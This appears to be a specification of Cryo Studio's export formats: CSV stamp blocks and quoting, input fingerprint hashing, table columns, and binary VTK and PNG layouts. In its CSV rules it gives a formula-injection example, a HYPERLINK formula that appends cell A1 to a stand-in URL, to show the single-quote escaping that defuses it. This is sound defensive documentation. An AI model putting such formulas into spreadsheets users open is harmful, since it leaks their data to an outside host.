# Export file formats (File > Export)

Contract for spec 1C, native app only. Two writers that follow this page must produce byte-identical files from the same result, stamp and export time. Format id: `cryostudio-export-1`.

This page was drafted with spec 1C under `docs/specs/drafts/docs/` and committed here by E17 step 1C.7, corrected against the builders at that commit (`native/apps/cryostudio/export_tables.cpp`, `export_stamp.cpp`, `export_field_vtk.cpp`, `ui/transient/transient_results_model.cpp`, `native/libs/app/src/csv_format.cpp` and `run_record.cpp`). The rule for formula cells below is part of format 1 from this first committed version on.

## Rules for every file

- Every export file, CSV, VTK or PNG, from File > Export, the sweep window's Export CSV, headless `--export-dir` or headless `--dump-sweep-csv`, is written through `writeExportFileAtomic` (`native/apps/cryostudio/export_write.hpp`): the bytes go to a temporary file in the destination's directory (`<name>.cryo-tmp-<pid>-<n>`), are flushed, and the temporary file is renamed over the final name. This is the write of the 1A atomic save (`writeProjectFileAtomic`). Files are written in binary: the bytes on disk are the bytes this page specifies.
- A failed write leaves the destination as it was: an earlier file keeps its bytes, no partial file sits under the final name, and the temporary file is removed. The window reports the failure through its file-error message; the command line prints `<tool>: export write failed for '<path>': <reason>` and exits non-zero.
- On Linux an export file the app creates or replaces gets mode 0600 (owner read and write), as a saved design does; the mode of a file it replaces is not kept.

## Rules for every CSV file

- Every CSV in the app is written through `csv_format` (`native/libs/app/include/cryo/app/csv_format.hpp`) and carries the stamp block below. Other specs (2E run history and sweep, 2D dP split rows) follow this page.
- UTF-8 with a byte-order mark (EF BB BF). LF line endings, including after the last line. Comma separator, `.` decimal mark. No current writer turns the BOM off. The `bom` option exists for an external schema that cannot take one, such as the bench predicted CSV.
- RFC 4180 quoting: a field is quoted only when it contains a comma, a double quote, CR or LF. An embedded quote is doubled.
- Formula characters (step 1C.7). A text cell that starts with `=`, `+`, `-`, `@`, a tab or a carriage return is written with a single quote (`'`) in front, and the quoting rule above then applies to the result, so a spreadsheet shows the cell as text and never evaluates it. Example: the label `=HYPERLINK("http://x/?"&A1,"click")` is written `"'=HYPERLINK(""http://x/?""&A1,""click"")"`. This covers every text cell: labels and ids of sources and bodies, placement keys, warning codes and texts, headers built from a label (a transient series `<label>_C`, a run-record metric `Tj:<label>_K`), and the run-record and sweep cells (id, label, status, error, sweep id and field, warning codes). Numbers are never text cells: a value written by `csvNumber` or `csvInt` keeps its leading minus sign and gets no quote.
- Stamp values are not quoted. Where a stamp value holds a comma, a spreadsheet splits the line there, so a piece after a comma that starts with `=`, `+`, `-`, `@`, a tab or a double quote gets the same single quote. No stamp value the app writes today holds a comma unless a user-chosen id does (the loop `station` line).
- Real numbers: `%.17g` of the value after unit conversion. Counts, ids, bins and iterations: `%lld`. Booleans: `true` or `false`.
- A non-finite value or an absent optional value is an empty field.
- Units: every GUI CSV uses screen units, named in each header or in the `unit` column. Headless SI dumps owned by other specs are not GUI exports.
- Conversions use `native/libs/app/include/cryo/app/units.hpp` (`toC`, `toBar`, `toKPa`, `toKJkg`, `toGs`, `toMm`), plus: m2 to cm2 times 1e4, m2 to mm2 times 1e6, W/m2 to W/cm2 divided by 1e4, kg to g times 1e3.
- Temperature differences stay in K. Power is always W (the screen switches to kW at 10 kW; files do not).
- Unit strings: `C`, `K`, `bar`, `kPa`, `g/s`, `W`, `cm2`, `mm`, `K/W`, `W/m2K`, `g`, `%`, and empty for dimensionless values.
- Stamp lines start with `#` and have the form `# key: value`. Readers that need a plain table skip them (pandas: `comment='#'`). Excel opens the file by double-click only when the Windows list separator is a comma; otherwise use Data > From Text/CSV with comma and `.`.
- Versioning: adding a column or a long-format row is additive and keeps `cryostudio-export-1`. Removing or renaming one bumps the format id.
- Default file name: the table id with `_` replaced by `-`, then `-YYYY-MM-DD.csv` (local date). Headless `--export-dir <dir>` (the directory must exist; an existing file is replaced as "Rules for every file" says) writes `<table id>.csv` and `temperature_field.vtk`. The window's File > Export uses the same rule for the VTK: `temperature-field-YYYY-MM-DD.vtk`.
- The save dialog. On Windows it is the system's save dialog, which asks before it replaces a file and adds the item's extension to a name typed without one. On Linux it is zenity with `--confirm-overwrite`, and the app adds the item's extension (`csv`, `vtk`, `png`) to a returned name whose last component has none. zenity asked about an overwrite only for the name it returned, so when the extension was added and a file of the extended name exists, the app asks once more (`zenity --question`: "<name> already exists. Replace it?") and saves nothing on No or when the question is closed.

## Stamp block

The BOM is followed by these lines in this order, then the header row:

```
# format: cryostudio-export-1
# table: <table id>
# app_version: <CRYO_APP_VERSION, or dev>
# commit: <CRYO_GIT_SHA: 40 hex, or unknown>
# engine_version: <see below>
# input_hash: fnv1a64:<16 lowercase hex>   (or: unavailable)
# inputs_current: true|false
# mesh: <see below>
# station: <branch id>/<station id>       (plate tables from a loop run only)
# exported_utc: YYYY-MM-DDTHH:MM:SSZ
# cancelled: true; partial; reached_t_s=<v>; requested_duration_s=<v>   (transient_march of a cancelled march only)
```

exported_utc is the wall clock in the GUI and the `--export-time` value headless (a headless sweep with no `--export-time` writes `unavailable`).

cancelled (step 1C.7) is written only in a `transient_march` file whose march the user cancelled. The engine returns such a march as ok with the completed prefix, so the rows stop at `reached_t_s`, the last `t_s` of the file, and not at the duration the march was asked to run, `requested_duration_s`. Both values are `%.17g`, in seconds. A march that was not cancelled has no such line, and its file is byte-identical to what it was before the line existed. The line is additive (E17 ruling 20): no format bump.

`releaseLine()` (build_info) is `Cryo Studio <app_version> (<commit, first 12>)`; with no commit it ends `(unknown)`. The PNG footer and the VTK title start with it. About (spec 1D) shows it through `aboutReleaseLine(identity, name)`, with `releaseLine()` as the identity.

engine_version is `engineStamp(result)` from export_stamp, the same string spec 2E stores:

- Cycle tables: `CYCLE_ENGINE_VERSION` from `native/libs/cycle/include/cryo/cycle/constants.hpp`. SystemResult carries no version, so this is the exporting build's constant. `TS_CYCLE_ENGINE_VERSION` in `cryo/types.hpp` is a different string and is not used.
- Plate tables: `provenance.engineVersion`, then `;tec=<v>`, `;ihs=<v>`, `;coupled=<v>`, `;channels=<v>` for each optional version present, then `;adaptive=<algorithmVersion>` for adaptive results. `;channels=` is `provenance.channelsEngineVersion`, present on Adaptive single-phase results only (spec 2D, `e7-sp-native-1.0.0`); a Uniform single-phase result carries that version as `provenance.engineVersion`. With no provenance block (E0 results) it is `NATIVE_ENGINE_VERSION`, the default of `ResultProvenance::engineVersion`. A loop run prefixes `plate-loop=<PlateLoopResult.engineVersion>;`.
- Transient: the plate rule above applied to the transient result's own provenance (`engineStamp(const TransientResult&)`, E17 ruling 19), so the file names the transient engine that ran (E9 or E16).
- Every optional version field of `ResultProvenance` is listed. A new field is added here and in `engineStamp` in the same PR. Spec 2D added `channelsEngineVersion` this way, as `;channels=<v>` after `;coupled=<v>` and before `;adaptive=`. The addition is additive: no format bump.
- `knownEngineVersions()` in export_stamp lists every version constant the build defines. Each `;`-separated component of an engine_version, without its `key=` prefix, is one of them. Spec 2E uses the list for its engine-updated check.

mesh (numbers are `%.6g`):

- Uniform: `uniform nx=<nx> ny=<ny> nz=<nz> dx_mm=<v> solid_cells=<count of solid == 1>`. Example: `uniform nx=40 ny=30 nz=6 dx_mm=0.5 solid_cells=7000`.
- Adaptive: `adaptive leaves=<cells.size()> min_cell_mm=<v> max_cell_mm=<v> resolution=<notChecked|targetMet|budgetExhausted|unresolved|cancelled>`. Example: `adaptive leaves=1 min_cell_mm=1 max_cell_mm=1 resolution=notChecked`.
- Cycle tables: `none`. Transient: `unavailable`.

inputs_current:

- Cycle and plate (spec 2E, step 2E.2): fingerprint equality. `fingerprintInputsCurrent` in export_stamp is true exactly when the result's admission fingerprint (`WindowAsyncController::publishedFingerprint(owner)`, the `input_hash` of the run that published it) and the current-state fingerprint are both present and equal. The current-state fingerprint is `currentPlateFingerprint(app)` or `currentCycleFingerprint(app)` from run_fingerprint: 1C's `submissionFingerprint` over `AppState::plateRunInputs()` or over the spec of `AppState::cycleRunInputs()`, which is what a Run would submit now, the solve-for designation and its junction-temperature limit included (step 2E.8). It is computed at export time, not taken from a cache. An undo back to the run's inputs therefore writes true again, and an export agrees with the run-history row of the same run. A retained `lastCompletedResult` is compared the same way. A state with no plate input, or a graph that does not compile, has no current fingerprint and writes false. The rule does not read the result's ok flag: only an ok result is exported (an ok=false result's export is disabled), as the revision rules it replaces required ok.
- Headless `--export-dir` exports the result the command has just solved from the inputs it holds, so it writes true for that result. The CLIs read `plateResultCurrent()` and the async cycle result, which give the same value there.
- Loop and loop-station: the revision rule, `plateLoopResultCurrent()`. run_fingerprint has no loop hash, and a station aliased into `plate.result` carries its loop run's fingerprint, never a plate one. An undo then redo back to identical inputs still writes false.
- Transient: the QW-3 stale expression is false. This is a revision rule too, with the same undo and redo caveat; no canonical transient input exists.

input_hash: FNV-1a 64-bit (offset basis 14695981039346656037, prime 1099511628211). `submissionFingerprint()` computes it when `WindowAsyncController` admits the run, user or startup-staged, before the request is moved into the submission. Headless runs call it on the request from `beginRunPlate`, `beginRunPlateLoop` or `beginRunCycle`. It runs over this byte stream:

1. Mesh buffers as raw little-endian float32 bytes: `mesh.positions`, then each non-null `sourceBodyComponents[i]->positions` in ascending i. A loop run does this for every station input, in branch order and then station order. A cycle run has no buffers.
2. The compact `nlohmann::json::dump()` (sorted keys) of the envelope object. Keys are written only when present:
   - `kind`: `plate`, `plateLoop` or `cycle`.
   - `input`: `canonicalPlateInputJson(input, MeshEncoding::Omit)` (plate). `spec`: `canonicalPlateLoopSpecJson(spec, MeshEncoding::Omit)` (loop) or `nlohmann::json(spec)` of the submitted `SystemSpec` (cycle). With `Omit`, every `positions` array is written as `[]`.
   - `coolantFluid`: `coolantFluidSpecToOjson`, re-parsed as `nlohmann::json`.
   - `coupledCycleSpec`: `nlohmann::json(SystemSpec)`.
   - `commandedChargeKg`: number.
   - `cycleSpec` (loop with a fromCycle sink): `nlohmann::json(SystemSpec)`.
   - `solveFor` (plate, step 2E.8): `{label, maxJunctionTemp}` of the input's solve-for designation, when the input carries one. `canonicalPlateInputJson` does not write it, because that dump is also `--dump-plate-json` and the `--check-input-vs-lower` comparison, and a design file never carries solve-for.
   - `stationSolveFor` (loop, step 2E.8): one `{station, solveFor}` for each station whose input carries a solve-for designation, in branch order and then station order; absent when none does.

A submission without solve-for hashes to the bytes it hashed to before step 2E.8, so the fingerprints that recorded run histories hold stay valid. Step 2E.8 checked every field of `PlateSimInput` and of `SystemSpec` against this stream; its evidence entry in `docs/design/e18-plate-authoring-status.md` holds the table.

Runtime choices (CPU or GPU backend, thread count) are not inputs. Transient exports write `unavailable`: there is no canonical transient input yet.

## cycle_state_points

Header: `loop_index,loop_id,refrigerant,point_id,label,P_bar,T_C,h_kJ_per_kg,s_kJ_per_kgK,rho_kg_per_m3,quality`

One row per StatePoint: loops in `SystemResult.loops` order, points in `statePoints` order. `quality` is empty for single-phase points.

## cycle_summary

Header: `scope,quantity,value,unit,note`

- `system`: net_capacity W; system_COP; compressor_power W (sum of Wcomp); cascade_Q W (cascade only); iterations; residual.
- `loop<i>:<loopId>`: Te C; Tc C; Pe bar; Pc bar; mass_flow g/s; pressure_ratio; discharge_T C; suction_superheat K; subcooling K; Q_suction_HX W (if present); evap_outlet_superheat K, TevapOut minus Te (if present); COP; Q_evap W; W_comp W; Q_cond W.
- `warning`: one row per `collectDisplayWarnings` entry. quantity is the code, value is info, warning or critical, unit is empty, note is `<source>: <message>`.

## plate_summary

Header: `scope,quantity,value,unit,note`

- `plate`: T_max C; T_max_x, T_max_y, T_max_z mm; T_base_avg C; R_jc K/W; dT_to_coolant K (Rjc times totalPower, as on screen); total_power W; wetted_area cm2; energy_balance % (relError times 100); Q_in W; Q_out W; iterations; residual.
- `channels` (if present): converged; total_dP kPa; duty W; then, by the result-level phase `PlateChannelsResult.phase` as the panel's "Mixed exit" row: for a single-phase or supercritical result, mixed_exit_T C only when the engine set `mixedExitTemperature` (no row otherwise); for a two-phase result or one with no phase, mixed_exit_superheat K; then outer_iterations.
- `channel<id>`: mdot g/s; dP kPa; then, per channel (E17 ruling 18: the channel's own `ChannelResult::phase`, else the result's phase), for a single-phase or supercritical channel exit_T C, the last Tf value (empty when Tf is empty), and for any other channel exit_quality (if present) and exit_superheat K; then dryout; dryout_margin K; h_mean W/m2K; charge g; length mm; then, only for a channel whose result carries `dPParts`, dP_friction kPa, dP_ports kPa and dP_accel kPa (spec 2D).
- `solve_for` (if present): allowable_power W; achieved_junction_T C; converged; solves.
- Each solved TEC contributes a `tec0`, `tec1`, … scope before the solve-for rows. Quantities are `cold_load`, `electrical_input`, and `heat_to_plate` in W, then `cold_face_T` and `hot_face_T` in °C. The note holds the source label. The channel `duty` row measures heat transferred to the flowing coolant.
- `warning`: quantity is the code, value is the severity, note is the message.

Which rows appear follows the Plate results panel model, so screen and file agree. New panel rows are added here as additive rows. Spec 2D's pressure-drop split adds `channel<id>` rows `dP_friction`, `dP_ports` and `dP_accel`, each in kPa, directly after that channel's `length` row (added in E18 2D.7). They are written from `ChannelResult::dPParts` through the panel model's `channelDpSplit`, which the panel's "ΔP split" row also reads, and are never computed by the exporter. A channel has them only when the engine stored `dPParts`: a single-phase channel the pressure floor did not act on and whose drop was not clamped at zero. Two-phase and supercritical channels, and a floored single-phase channel, have none. Where they are present the three values sum to that channel's `dP`. The rows are additive, so the format stays `cryostudio-export-1`.

## plate_channel_march

Header: `channel_id,bin,s_mm,T_fluid_C,P_bar,quality,h_W_per_m2K,q_wall_W_per_cm2`

One row per channel per bin, in `channels` order, for bins 0 to len(s) minus 1. A per-bin vector shorter than `s` gives an empty field. `quality` is decided per channel (E17 ruling 18): it is empty for a channel whose own `ChannelResult::phase`, or the result's `PlateChannelsResult::phase` when the channel's is absent, is SinglePhase or Supercritical, and written otherwise.

## plate_sources

Header: `kind,key,applied_power_W,cell_count,T_base_avg_C,T_junction_avg_C,T_junction_peak_C,T_mean_C,T_mating_avg_C,R_contact_Kmm2_per_W,interface_drop_K,landed_area_mm2,flux_W_per_cm2,depth_cells,note`

Rows appear in kind order: estimate, contact, body, placement. Columns not listed for a kind are empty.

- `estimate` (uniform results; the rows the panel shows from `junctionEstimates`): key, cell_count (columns), T_junction_avg_C (meanT).
  A TEC source omits this copper-derived estimate. Its module temperatures appear in the plate summary and its modeled junction appears in a `contact` row when a contact stack is present.
- `contact`: key (the label, or `source <n>` counting from 1), applied_power_W, T_base_avg_C, T_junction_avg_C (junctionTemp), T_junction_peak_C, R_contact_Kmm2_per_W. note is `on IHS` when onIhs is set.
- `body`: key (id), applied_power_W, cell_count, T_junction_peak_C (junctionTemp), T_mean_C, T_mating_avg_C, R_contact_Kmm2_per_W (interfaceR), interface_drop_K. note is the fidelity, or `not placed` when cellCount is 0.
- `body` temperatures are written only for a placed body (cellCount above 0); R_contact_Kmm2_per_W and interface_drop_K only when the body has an interface resistance.
- `placement`: key `<key> (<kind>)`, applied_power_W, cell_count, landed_area_mm2, flux_W_per_cm2, depth_cells (uniform results only; an adaptive result leaves it empty).

## transient_march

Single-phase water marches add `heat_to_plate_W`, `water_enthalpy_gain_W`, and `solid_storage_change_J` after the temperature series. An active module adds `tec_electrical_W` summed over the stages. Row zero is the steady seed and has zero storage change.

The stamp block, then `t_s` and the columns from `transientCsvColumns`. Every temperature series is converted with `toC` and its suffix is `_C`, not `_K`; the series header is the series label and `_C`, a text cell under the formula rule. Pool and film columns keep their names and SI units. Non-finite cells are empty (they were `nan` before format 1). input_hash and mesh are `unavailable`. A cancelled march adds the `cancelled` stamp line (see "Stamp block").

## run_records (run history and sweep)

Written by `runRecordsCsv` (`native/libs/app/include/cryo/app/run_record.hpp`) through `csv_format`: the sweep window's Export CSV (`sweep-<field>-YYYY-MM-DD.csv`) in screen units, and the headless `--dump-sweep-csv` in SI units (a headless dump, not a GUI export; its `status` column is empty). The stamp block is the one above with `table: run_records`; `engine_version`, `input_hash` and `inputs_current` read `per-row` and `mesh` reads `unavailable`, because each row carries its own.

Header: `id,kind,label,created_utc,status,engine_version,input_hash,backend,ok,error,sweep_id,sweep_field,sweep_value[_<unit>]`, then one `<key>[_<unit>]` column per metric (the union over the rows, in order of first appearance), then `warnings` (codes joined by `;`). A `/` in a unit suffix is written `_per_`. A missing or non-finite value is an empty cell. Every text cell, the user's run label included, follows the formula rule.

## Temperature field: legacy VTK, binary

ParaView opens it with File > Open. Coordinates are in metres, as the result stores them, and temperature is in degrees C. Binary payloads are big-endian, and an LF follows each binary block.

- Line 1: `# vtk DataFile Version 3.0`
- Line 2: `<releaseLine()> <input_hash> units=m,C`, then ` inputs_current=false` when the result's inputs changed since the run (D-E17-8; a current result's line is unchanged). At most 255 bytes: when the title would be longer, only the release line is shortened, from its end, so the hash, the units token and the `inputs_current=false` token are always whole.
- Line 3: `BINARY`

Uniform result (cells in the solver's x-fastest order `i + n_x\,(j + n_y\,k)`, which is also VTK's order):

```
DATASET STRUCTURED_POINTS
DIMENSIONS <nx+1> <ny+1> <nz+1>
ORIGIN <origin x m> <origin y m> <origin z m>
SPACING <dx m> <dx m> <dx m>
CELL_DATA <nx*ny*nz>
SCALARS T_C float 1
LOOKUP_TABLE default
<float32 per cell: float(double(T) - 273.15); NaN for void>
SCALARS solid unsigned_char 1
LOOKUP_TABLE default
<one byte per cell: solid>
```

ORIGIN and SPACING use `%.17g`.

Adaptive result (N = non-excluded cells, in `cells` order; points are not shared between cells):

```
DATASET UNSTRUCTURED_GRID
POINTS <8N> double
<per cell, m, from min (x0,y0,z0) and max (x1,y1,z1): (x0,y0,z0) (x1,y0,z0) (x0,y1,z0) (x1,y1,z0) (x0,y0,z1) (x1,y0,z1) (x0,y1,z1) (x1,y1,z1)>
CELLS <N> <9N>
<int32 per cell c: 8, 8c, 8c+1, ..., 8c+7>
CELL_TYPES <N>
<int32 11 per cell>
CELL_DATA <N>
SCALARS T_C double 1
LOOKUP_TABLE default
<float64 per cell: temperature - 273.15>
SCALARS is_body unsigned_char 1
LOOKUP_TABLE default
<one byte per cell: 1 when bodyId is not empty>
VECTORS heat_flux_W_per_cm2 double
<3 float64 per cell: heatFlux / 1e4; block written only when every cell has heatFlux>
```

## Images: PNG

- Window image: the work area below the main menu bar.
- Plate viewport image: the Plate viewport child window only.

Both are 8-bit RGB, encoded by stb_image_write. The capture frame draws a footer (one line where it fits) at the bottom of the captured area:

`<releaseLine()> | result: <cycle|plate|none> | <input_hash> | <mesh> | <exported_utc>`

then ` | inputs_current: false` when the result's inputs changed since the run (D-E17-8; a current result's footer is unchanged). With `result: none` the hash and mesh are left out: `<releaseLine()> | result: none | <exported_utc>`. Every value comes from the export stamp, so no other clock value reaches the file. The footer covers the bottom strip of the captured area for that one frame; where one line does not fit, the font shrinks to at most 60 % of its size, then the line wraps at its ` | ` separators. Default file names: `window-image-YYYY-MM-DD.png` and `plate-viewport-image-YYYY-MM-DD.png` (local date). The PNG holds no time chunk.

Which result stamps the image:

- Plate viewport image: the result the viewport draws, `retainedPlateViewportResult(plate.result, plate.lastCompletedResult)`.
- Window image: the active view's result. Builder and Results use the cycle result; Platelab uses the viewport rule above; any other view, or no result, writes `result: none` and omits hash and mesh.
- A retained `lastCompletedResult` in the viewport is stamped from that result (its engine version and mesh, the ledger's hash for it). Its `inputs_current` is compared by fingerprint like any plate result (step 2E.2b). A result whose `ok` is false counts as no result.

Legends, axes and labels are whatever the screen shows.
